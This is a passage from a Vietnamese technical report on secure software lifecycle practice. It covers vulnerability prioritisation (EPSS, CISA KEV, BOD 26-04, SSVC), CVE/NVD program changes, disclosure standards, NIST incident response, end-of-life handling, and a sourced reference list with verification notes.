- **EPSS (Exploit Prediction Scoring System)** – FIRST EPSS SIG: mô hình machine learning ước tính **xác suất một CVE bị khai thác trong thực tế trong 30 ngày tới**; công bố điểm (0–1) và percentile **hằng ngày**, miễn phí qua API. Nguồn: [FIRST EPSS](https://www.first.org/epss/).
- **Phiên bản**: v1 (2021), v2 (2022), v3 (03/2023), **v4 (17/03/2025)**. File dữ liệu chính thức hiện tại (score ngày 22/12/2026) ghi `model_version: v2026.06.15`, tức mô hình mới triển khai **15/06/2026**, được các nguồn thứ cấp gọi là **EPSS v5** (Empirical Security – đơn vị đồng phát triển – phát thông cáo báo chí về v5 ngày 13/05/2026; bài blog "EPSS V5 Is Here" ghi ngày phát hành 15/06, trùng với model_version). Thông báo chính thức của FIRST về "v5": **(chưa xác minh)**. Nguồn: [EPSS data file](https://epss.empiricalsecurity.com/epss_scores-current.csv.gz) (header model_version), [Empirical Security – EPSS v4](https://research.empiricalsecurity.com/research/introducing-epss-version-4), [Empirical – EPSS V5 Is Here](https://research.empiricalsecurity.com/research/epss-v5-is-here).
- **Cách dùng**: CVSS đo *mức nghiêm trọng*, EPSS đo *khả năng bị khai thác*, KEV là *bằng chứng đã bị khai thác* → kết hợp cả ba để ưu tiên.

### 5.3. CISA KEV, BOD 22-01 và BOD 26-04
- **BOD 22-01** "Reducing the Significant Risk of Known Exploited Vulnerabilities" ban hành **03/11/2021**, tạo **KEV Catalog**. Các cơ quan liên bang dân sự (FCEB) phải khắc phục theo hạn trong catalog: ban đầu **6 tháng** cho CVE có ID trước 2021 và **2 tuần** cho CVE từ 2021 trở đi; các KEV mới thêm có cột *due date* riêng. Tiêu chí đưa vào KEV: có CVE ID, có bằng chứng bị khai thác thực tế, có hướng khắc phục rõ ràng. Nguồn: [BOD 22-01](https://www.cisa.gov/binding-operational-directive-22-01), [PDF BOD 22-01](https://www.cisa.gov/sites/default/files/publications/Reducing_the_Significant_Risk_of_Known_Exploited_Vulnerabilities_211103.pdf), [KEV Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog).
- Số lượng KEV: ~1.484 mục cuối 2025 theo nguồn thứ cấp **(chưa xác minh với CISA)**; tra trực tiếp catalog để có số hiện tại.
- Dù chỉ bắt buộc với cơ quan liên bang Mỹ, KEV được khuyến nghị cho mọi tổ chức như danh sách "vá trước tiên".
- **Cập nhật quan trọng – BOD 26-04 (10/06/2026)** "Prioritizing Security Updates Based on Risk": CISA chuyển từ hạn cố định theo KEV sang **ưu tiên theo rủi ro** (dựa trên SSVC). Thông cáo CISA nói BOD 26-04 "harmonizes and improves" **BOD 19-02** và **BOD 22-01**; theo Tenable/BleepingComputer, BOD 26-04 **thay thế** hai directive này (việc thay thế chính thức: **chưa đối chiếu được với văn bản directive** do cisa.gov chặn truy cập tự động). Theo phân tích của Tenable, mỗi lỗ hổng được đánh giá theo 4 biến nhị phân: **Publicly exposed**, **có trong KEV**, **Automatable**, **Technical Impact (total/partial)** → 5 mức hạn: 3 ngày kèm forensic triage (KEV + total control), 3 ngày, 14 ngày, 60 ngày, và "fix on system upgrade". Yêu cầu kèm theo: gắn tag tài sản public-facing, attest hằng quý IP/domain public, kiểm tra dấu hiệu bị xâm nhập trước khi vá trong một số kịch bản. Nguồn: [CISA bulletin 10/06/2026](https://content.govdelivery.com/accounts/USDHSCISA/bulletins/41b445a), [CISA BOD 26-04](https://www.cisa.gov/news-events/directives/bod-26-04-prioritizing-security-updates-based-risk), [Tenable FAQ](https://www.tenable.com/blog/cisa-bod-26-04-FAQ-vulnerability-remediation-impact).
  - Ý nghĩa: KEV vẫn là một đầu vào quan trọng nhưng **không còn là yếu tố duy nhất** quyết định hạn vá; mức độ phơi nhiễm của tài sản (exposure) trở thành trung tâm – rất gần với cách SSVC tiếp cận.

### 5.4. SSVC
- **SSVC (Stakeholder-Specific Vulnerability Categorization)** do CERT/CC (SEI – Carnegie Mellon) phát triển: thay vì một điểm số, dùng **cây quyết định** theo vai trò (supplier, deployer, coordinator). Nguồn: [CERT/CC SSVC](https://certcc.github.io/SSVC/).
- **CISA SSVC** (dành cho deployer): decision points **Exploitation** (none/public PoC/active), **Automatable** (yes/no), **Technical Impact** (partial/total), **Mission Prevalence** và **Public Well-being Impact** (gộp thành Mission & Well-being). Kết quả: **Track**, **Track\***, **Attend**, **Act**. Nguồn: [CISA SSVC](https://www.cisa.gov/stakeholder-specific-vulnerability-categorization-ssvc), [CISA SSVC Guide (PDF, 11/2022)](https://www.cisa.gov/sites/default/files/publications/cisa-ssvc-guide%20508c.pdf).

### 5.5. Patch management & SLA
- Đặt SLA theo kết hợp mức nghiêm trọng + khai thác: vd KEV/EPSS cao + hệ thống Internet-facing → vài ngày; Critical → ≤ 7–15 ngày; High → ≤ 30 ngày... (SLA cụ thể là **quy ước nội bộ**, không phải chuẩn chung).
- Có quy trình **ngoại lệ** (risk acceptance có hạn, biện pháp bù trừ như WAF virtual patch).

### 5.6. Hệ sinh thái CVE/NVD 2024–2026: các biến động cần biết
- **NVD backlog**: từ **đầu 2024 (khoảng 02/2024)** NVD gần như ngừng enrich (gán CVSS, CPE, CWE) cho phần lớn CVE mới, tạo backlog hàng chục nghìn CVE. Tháng **4/2025** NIST đánh dấu các CVE công bố **trước 2018** là **"Deferred"**. Nguồn: [NVD news](https://nvd.nist.gov/general/news), [SecurityWeek](https://www.securityweek.com/nist-puts-pre-2018-cves-on-back-burner-as-it-works-to-clear-backlog/).
- **15/04/2026 – NVD chuyển sang mô hình enrich theo rủi ro**: chỉ ưu tiên enrich (1) CVE trong **CISA KEV** (mục tiêu trong 1 ngày làm việc), (2) CVE của phần mềm dùng trong chính phủ liên bang, (3) **critical software** theo EO 14028. CVE còn lại gắn nhãn *"Lowest Priority – not scheduled for immediate enrichment"*; mọi CVE backlog có ngày công bố trên NVD trước **01/03/2026** chuyển sang **"Not Scheduled"**; NIST không còn mặc định gán điểm riêng khi CNA đã cung cấp điểm. Lý do: số CVE gửi lên tăng **263%** từ 2020 đến 2025; NIST đã enrich gần **42.000** CVE năm 2025. Nguồn: [NIST – NIST Updates NVD Operations to Address Record CVE Growth](https://www.nist.gov/news-events/news/2026/04/nist-updates-nvd-operations-address-record-cve-growth).
- **Chương trình CVE – sự kiện hợp đồng MITRE (04/2025)**: MITRE cảnh báo hợp đồng CISA–MITRE vận hành chương trình CVE hết hạn **16/04/2025**. Ngay trước khi hết hạn, CISA kích hoạt điều khoản gia hạn **11 tháng (đến 16/03/2026)**. Cùng ngày, một nhóm thành viên CVE Board thành lập **CVE Foundation** (phi lợi nhuận) để đảm bảo tính độc lập của chương trình. Nguồn: [CISA – Statement on the CVE Program](https://www.cisa.gov/news-events/news/statement-matt-hartman-cve-program), [The Record](https://therecord.media/cisa-extends-cve-program-contract-with-mitre), [The Register](https://www.theregister.com/2025/04/16/cve_program_funding_save/).
- **03/2026**: báo chí đưa tin CISA và MITRE đã đàm phán lại hợp đồng, chương trình CVE được "fully funded" và chuyển thành khoản mục ngân sách được bảo vệ; tuy nhiên điều khoản, thời hạn, giá trị hợp đồng mới **(chưa xác minh từ nguồn chính thức)**. Nguồn thứ cấp: [CSO Online](https://www.csoonline.com/article/4142600/).
- Song song: EU vận hành **EUVD** (ENISA, 2025) và GCVE như các nguồn bổ sung **(chưa xác minh chi tiết)**.
- **Hệ quả cho SSDLC**: không phụ thuộc một nguồn duy nhất; kết hợp NVD + CNA/vendor advisory (CSAF) + OSV + GitHub Advisory + KEV + EPSS; tự chấm CVSS-BTE cho môi trường của mình.

---

## 6. Vulnerability Disclosure và PSIRT

### 6.1. Chuẩn ISO/IEC
- **ISO/IEC 29147:2018** – *Vulnerability disclosure*: hướng dẫn nhà cung cấp **tiếp nhận** báo cáo lỗ hổng từ bên ngoài và **công bố** thông tin khắc phục (advisory). Nguồn: [ISO/IEC 29147:2018](https://www.iso.org/standard/72311.html).
- **ISO/IEC 30111:2019** (ấn bản 2, 01/10/2019) – *Vulnerability handling processes*: quy trình **nội bộ** xử lý lỗ hổng: xác minh, phân loại, phát triển bản vá, phát hành, rút kinh nghiệm. Nguồn: [ISO/IEC 30111:2019](https://www.iso.org/standard/69725.html).
- Hai chuẩn bổ trợ nhau: 29147 là "giao diện bên ngoài", 30111 là "quy trình bên trong".

### 6.2. security.txt – RFC 9116
- **RFC 9116** "A File Format to Aid in Security Vulnerability Disclosure" (E. Foudil, Y. Shafranovich), **04/2022**, Informational (không phải Standards Track). File đặt tại `/.well-known/security.txt`. Trường **bắt buộc**: `Contact`, `Expires`; tùy chọn: `Encryption`, `Acknowledgments`, `Preferred-Languages`, `Canonical`, `Policy`, `Hiring`. Khuyến nghị ký bằng OpenPGP. Nguồn: [RFC 9116](https://www.rfc-editor.org/rfc/rfc9116).

### 6.3. FIRST PSIRT Services Framework
- **v1.1 (Spring 2020)**: mô tả các dịch vụ của **PSIRT** (Product Security Incident Response Team) theo cấu trúc *service area → service → function → sub-function*. Các service area: (1) Stakeholder Ecosystem Management, (2) Vulnerability Discovery (Intake), (3) Vulnerability Triage and Analysis, (4) Remediation, (5) Vulnerability Disclosure, (6) Training and Education. Có kèm *PSIRT Maturity Document* (3 mức trưởng thành). Nguồn: [FIRST PSIRT Services Framework](https://www.first.org/standards/frameworks/psirts/psirt_services_framework_v1.1). (Tên chính xác 6 service area đối chiếu từ trí nhớ và mục lục bản v1.1; nên kiểm tra lại PDF.)
- Phân biệt: **CSIRT** xử lý sự cố của hạ tầng tổ chức; **PSIRT** xử lý lỗ hổng trong **sản phẩm** tổ chức bán/phát hành.

### 6.4. Vulnerability Disclosure Policy (VDP) và Bug bounty
- **VDP**: cam kết công khai về kênh báo cáo, phạm vi, **safe harbor** pháp lý cho nhà nghiên cứu thiện chí, thời hạn phản hồi. Với cơ quan liên bang Mỹ, **BOD 20-01** (2020) yêu cầu có VDP. Nguồn: [CISA BOD 20-01](https://www.cisa.gov/news-events/directives/bod-20-01-develop-and-publish-vulnerability-disclosure-policy).
- **Coordinated Vulnerability Disclosure (CVD)**: thời hạn công bố thông lệ, vd Google Project Zero 90 ngày ([policy](https://googleprojectzero.blogspot.com/p/vulnerability-disclosure-policy.html)).
- **Bug bounty**: VDP + **thưởng tiền**; thường qua nền tảng (HackerOne, Bugcrowd, Intigriti, YesWeHack). Điều kiện tiên quyết: đã có quy trình xử lý lỗ hổng trưởng thành (30111), nếu không sẽ "ngập" báo cáo.
- Liên hệ pháp lý: **EU Cyber Resilience Act** (Regulation (EU) 2024/2847) yêu cầu nhà sản xuất có chính sách CVD; **từ 11/09/2026** nhà sản xuất phải báo cáo **lỗ hổng đang bị khai thác** và **sự cố nghiêm trọng** (Điều 14) qua **ENISA Single Reporting Platform (SRP)** (một lần nộp, tự chuyển tới CSIRT quốc gia và ENISA); các yêu cầu an ninh chính áp dụng từ **11/12/2027**. Nguồn: [ENISA – CRA SRP launched](https://www.enisa.europa.eu/news/the-cra-single-reporting-platform-is-launched), [European Commission – CRA reporting](https://digital-strategy.ec.europa.eu/en/policies/cra-reporting). (Mốc thời hạn từng bước 24h/72h/14 ngày theo văn bản CRA: chưa đối chiếu trực tiếp.)

---

## 7. Ứng cứu sự cố – NIST SP 800-61 Rev. 3

- **Ban hành**: **03/04/2025**, tên đầy đủ *"Incident Response Recommendations and Considerations for Cybersecurity Risk Management: A CSF 2.0 Community Profile"*; **thay thế Rev. 2 (2012)**. Nguồn: [NIST CSRC – SP 800-61r3](https://csrc.nist.gov/pubs/sp/800/61/r3/final), [NIST news 04/2025](https://www.nist.gov/news-events/news/2025/04/nist-revises-sp-800-61-incident-response-recommendations-and-considerations).
- **Thay đổi cấu trúc**: Rev. 2 dùng vòng đời 4 pha (*Preparation → Detection & Analysis → Containment, Eradication & Recovery → Post-Incident Activity*). Rev. 3 **bỏ mô hình vòng đời riêng**, gắn IR vào **6 Function của NIST CSF 2.0**:
  - **Govern (GV)**, **Identify (ID)**, **Protect (PR)** → nhóm *chuẩn bị* (Preparation) và cải tiến liên tục (Improvement – ID.IM).
  - **Detect (DE)**, **Respond (RS)**, **Recover (RC)** → nhóm *ứng phó sự cố* (incident response).
  - Khuyến nghị được trình bày theo từng **Category/Subcategory** của CSF 2.0 (dạng Community Profile), có mức ưu tiên; tài nguyên tham khảo chi tiết được chuyển lên website NIST (CPRT) để cập nhật linh hoạt.
- **Ý nghĩa cho SSDLC**: IR không chỉ là việc của SOC mà gắn với quản trị rủi ro toàn tổ chức; *Lessons learned* (ID.IM) phải phản hồi về giai đoạn Requirements/Design (vòng phản hồi trong sơ đồ SSDLC).
- Tham khảo thêm: [NIST CSF 2.0 (CSWP 29, 26/02/2024)](https://www.nist.gov/cyberframework).

---

## 8. Ngừng hỗ trợ (Decommissioning / End-of-Life)

- **Công bố lịch EOL trước** (end-of-sale, end-of-support, end-of-life), thông báo khách hàng, hướng dẫn migration. EU CRA yêu cầu nhà sản xuất công bố **thời gian hỗ trợ** (support period) cho sản phẩm.
- **Thu hồi**: khóa ký, chứng chỉ, API key, tài khoản dịch vụ, DNS record (chống **subdomain takeover**), bucket/endpoint cũ; gỡ khỏi registry hoặc đánh dấu deprecated.
- **Xóa dữ liệu an toàn** theo **NIST SP 800-88 Rev. 2** (*Guidelines for Media Sanitization*, bản final **26/09/2025**, thay thế Rev. 1 năm 2014): vẫn dùng các mức Clear / Purge / Destroy nhưng chuyển trọng tâm sang **xây dựng chương trình sanitization cấp tổ chức** thay vì kỹ thuật theo từng loại media. Nguồn: [NIST SP 800-88r2](https://csrc.nist.gov/pubs/sp/800/88/r2/final).
- **Lưu trữ** artifact, SBOM, log theo yêu cầu pháp lý để phục vụ điều tra sau này.
- **Phía người dùng**: phần mềm/thiết bị EOL là rủi ro lớn – xem 3CX (X_TRADER EOL là điểm khởi đầu). **CISA BOD 26-02** "Mitigating the Risk from End-of-Support Edge Devices" (05/02/2026) yêu cầu các cơ quan liên bang xử lý thiết bị biên hết hỗ trợ (nội dung chi tiết **chưa xác minh**; ngày lấy từ chú thích trong tài liệu CISA SBOM 2026). Nguồn: [CISA BOD 26-02](https://www.cisa.gov/news-events/directives/bod-26-02-mitigating-risk-end-support-edge-devices).

---

## 9. Tóm tắt ánh xạ: Case study → Giai đoạn SSDLC → Biện pháp

| Sự cố | Giai đoạn thất bại | Biện pháp chính |
|---|---|---|
| SolarWinds | Build | SLSA Build L3, reproducible build, giám sát build server |
| Codecov | Release (secret trong image), CI phía người dùng | Secret scanning image, verify checksum/chữ ký, OIDC |
| Log4Shell | Design (thư viện), Operations (thiếu inventory) | SBOM, SCA, virtual patching, egress filtering |
| 3CX | Build, Decommissioning (phần mềm EOL) | Cô lập build env, quản lý EOL, HSM cho khóa ký |
| XZ Utils | Source/Release upstream | Two-party review (Source L4), build từ VCS, reproducible build |
| tj-actions | Build (CI/CD) | Pin SHA, least-privilege token, giám sát runner |
| npm 2025 | Implementation/Build, Release phía maintainer | Phishing-resistant MFA, Trusted Publishing, cooldown, ignore-scripts |

---

## Nguồn tham khảo

**Release & hardening**
1. Microsoft SDL Practices – https://www.microsoft.com/en-us/securityengineering/sdl/practices
2. NIST SP 800-218 (SSDF) – https://csrc.nist.gov/pubs/sp/800/218/final
3. CIS Benchmarks – https://www.cisecurity.org/cis-benchmarks
4. OWASP Secrets Management Cheat Sheet – https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html

**SBOM / VEX / CSAF**
5. NTIA, The Minimum Elements for an SBOM (12/07/2021) – https://www.ntia.gov/report/2021/minimum-elements-software-bill-materials-sbom
6. CISA, Request for comment 2025 Minimum Elements (22/08/2025) – https://www.cisa.gov/news-events/alerts/2025/08/22/cisa-requests-public-comment-updated-guidance-software-bill-materials
7. CISA et al., 2026 Minimum Elements for a SBOM (29/07/2026) – https://www.ic3.gov/CSA/2026/260729.pdf
8. NSA press release (2026 SBOM) – https://www.nsa.gov/Press-Room/Press-Releases-Statements/Press-Release-View/Article/4558391/nsa-collaborates-with-cisa-to-co-author-the-updated-software-bill-of-materials/
9. SPDX specifications – https://spdx.dev/use/specifications/
10. CycloneDX v1.7 released – https://cyclonedx.org/news/cyclonedx-v1.7-released
11. ECMA-424 – https://ecma-international.org/publications-and-standards/standards/ecma-424/
12. CISA, Minimum Requirements for VEX (04/2023) – https://www.cisa.gov/sites/default/files/2023-04/minimum-requirements-for-vex-508c.pdf
13. OASIS CSAF 2.1 CSD02 – https://docs.oasis-open.org/csaf/csaf/v2.1/csd02/csaf-v2.1-csd02.pdf

**SLSA / Sigstore / in-toto / Scorecard**
14. SLSA v1.2 announcement – https://slsa.dev/blog/2025/11/announce-slsa-v1.2
15. SLSA v1.2 Build Track – https://slsa.dev/spec/v1.2/build-track-basics
16. SLSA v1.2 Source Track – https://slsa.dev/spec/v1.2/source-requirements
17. Sigstore – Rekor v2 GA – https://blog.sigstore.dev/rekor-v2-ga/
18. in-toto – https://in-toto.io/
19. OpenSSF Scorecard checks – https://github.com/ossf/scorecard/blob/main/docs/checks.md
20. A. Birsan, Dependency Confusion (2021) – https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610

**Case studies**
21. CISA ED 21-01 (SolarWinds) – https://www.cisa.gov/emergency-directive-21-01
22. CISA AA20-352A – https://www.cisa.gov/uscert/ncas/alerts/aa20-352a
23. Codecov Security Update / Post-mortem – https://about.codecov.io/security-update/ ; https://about.codecov.io/apr-2021-post-mortem/
24. Apache Log4j Security Vulnerabilities – https://logging.apache.org/log4j/2.x/security.html
25. Mandiant, 3CX Software Supply Chain Compromise – https://cloud.google.com/blog/topics/threat-intelligence/3cx-software-supply-chain-compromise
26. A. Freund, oss-security (29/03/2024) – https://www.openwall.com/lists/oss-security/2024/03/29/4
27. Red Hat CVE-2024-3094 – https://access.redhat.com/security/cve/cve-2024-3094
28. CISA alert tj-actions (18/03/2025) – https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066
29. NVD CVE-2025-30066 – https://nvd.nist.gov/vuln/detail/CVE-2025-30066
30. CISA alert npm/Shai-Hulud (23/09/2025) – https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem
31. Datadog, Shai-Hulud 2.0 – https://securitylabs.datadoghq.com/articles/shai-hulud-2.0-npm-worm/
32. Semgrep, chalk/debug compromise – https://semgrep.dev/blog/2025/chalk-debug-and-color-on-npm-compromised-in-new-supply-chain-attack

**Operations & vulnerability management**
33. OWASP Logging Cheat Sheet – https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html
34. FIRST CVSS v4.0 – https://www.first.org/cvss/v4-0/
35. NVD – CVSS v4.0 official support – https://nvd.nist.gov/general/news/cvss-v4-0-official-support
36. FIRST EPSS – https://www.first.org/epss/
37. CISA BOD 22-01 – https://www.cisa.gov/binding-operational-directive-22-01
38. CISA KEV Catalog – https://www.cisa.gov/known-exploited-vulnerabilities-catalog
39. CERT/CC SSVC – https://certcc.github.io/SSVC/
40. CISA SSVC – https://www.cisa.gov/stakeholder-specific-vulnerability-categorization-ssvc
41. NIST, NVD operations update (04/2026) – https://www.nist.gov/news-events/news/2026/04/nist-updates-nvd-operations-address-record-cve-growth
42. CISA statement on CVE Program (04/2025) – https://www.cisa.gov/news-events/news/statement-matt-hartman-cve-program
43. The Record, CISA extends CVE contract – https://therecord.media/cisa-extends-cve-program-contract-with-mitre

**Disclosure & IR & EOL**
44. ISO/IEC 29147:2018 – https://www.iso.org/standard/72311.html
45. ISO/IEC 30111:2019 – https://www.iso.org/standard/69725.html
46. RFC 9116 – https://www.rfc-editor.org/rfc/rfc9116
47. FIRST PSIRT Services Framework – https://www.first.org/standards/frameworks/psirts/
48. CISA BOD 20-01 – https://www.cisa.gov/news-events/directives/bod-20-01-develop-and-publish-vulnerability-disclosure-policy
49. NIST SP 800-61 Rev. 3 – https://csrc.nist.gov/pubs/sp/800/61/r3/final
50. NIST SP 800-88 Rev. 2 (09/2025) – https://csrc.nist.gov/pubs/sp/800/88/r2/final
51. CISA BOD 26-02 – https://www.cisa.gov/news-events/directives/bod-26-02-mitigating-risk-end-support-edge-devices
52. CISA BOD 26-04 (10/06/2026) – https://www.cisa.gov/news-events/directives/bod-26-04-prioritizing-security-updates-based-risk ; bulletin: https://content.govdelivery.com/accounts/USDHSCISA/bulletins/41b445a
53. Tenable, BOD 26-04 FAQ – https://www.tenable.com/blog/cisa-bod-26-04-FAQ-vulnerability-remediation-impact
54. ENISA, CRA Single Reporting Platform – https://www.enisa.europa.eu/news/the-cra-single-reporting-platform-is-launched
55. EPSS current data file (model_version header) – https://epss.empiricalsecurity.com/epss_scores-current.csv.gz

## Ghi chú kiểm định

- Ngày kiểm định: 2026-12-23 (kiểm định viên độc lập).
- Số khẳng định đã kiểm: ~60 (ưu tiên các mốc 2025–2026, CVE/case study, chuẩn và URL mẫu). Nguồn đối chiếu: PDF "2026 Minimum Elements for a SBOM" (bản host tại ic3.gov của FBI – đồng tác giả; nội dung khớp: ngày 29/07/2026, 18 cơ quan đồng tác giả, 17 data field, thay đổi Practices), NVD API (ngày công bố, cisaExploitAdd, CVSS), NIST (NVD 15/04/2026, SP 800-61r3, SP 800-88r2), slsa.dev, blog.sigstore.dev, ecma-international.org, cyclonedx.org, rfc-editor.org, OASIS, MITRE ATT&CK, file dữ liệu EPSS, CISA bulletin BOD 26-04, Tenable.
- Số lỗi đã sửa: 6 (ECMA-424 2nd edition đã phê chuẩn; ngày KEV của CVE-2025-30066/30154; khung thời gian tj-actions; ngày phê duyệt CSAF 2.0; ngày EPSS v5; tham chiếu chéo mục IR) + 1 bổ sung (SPDX 3.1 RC1).
- Còn chưa đối chiếu được với văn bản gốc trên cisa.gov (chặn truy cập tự động): bảng hạn chi tiết của BOD 26-04, nội dung chi tiết BOD 26-02.
